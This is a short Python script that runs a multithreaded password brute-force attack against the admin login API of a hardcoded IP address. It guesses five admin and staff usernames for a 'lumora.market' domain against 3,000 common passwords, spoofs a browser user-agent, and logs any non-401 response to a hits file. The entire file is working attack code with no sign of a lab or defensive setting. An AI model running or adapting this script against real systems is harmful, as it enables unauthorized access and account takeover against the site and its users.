import requests, time
from concurrent.futures import ThreadPoolExecutor

B = "http://20.207.193.56:8800"
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
users = ["admin", "staff", "admin@lumora.market", "staff@lumora.market", "seller@lumora.market"]
pws = [l.strip() for l in open("top10k.txt") if l.strip()][:3000]


def try_pair(t):
    u, p = t
    try:
        r = requests.post(B + "/api/admin/login", json={"user": u, "pass": p}, headers={'User-Agent': UA}, timeout=15)
        if r.status_code != 401:
            with open("HIT.txt", "a") as f:
                f.write(f"{u}:{p} => {r.status_code} {r.text[:200]}\n")
            return (u, p, r.status_code, r.text[:200])
    except Exception:
        return None


pairs = [(u, p) for u in users for p in pws]
t0 = time.time()
with ThreadPoolExecutor(max_workers=12) as ex:
    for i, res in enumerate(ex.map(try_pair, pairs)):
        if res:
            print("HIT", res, flush=True)
        if i and i % 2000 == 0:
            print("tried", i, "/", len(pairs), "%.0fs" % (time.time() - t0), flush=True)
print("BRUTE DONE", time.time() - t0, flush=True)
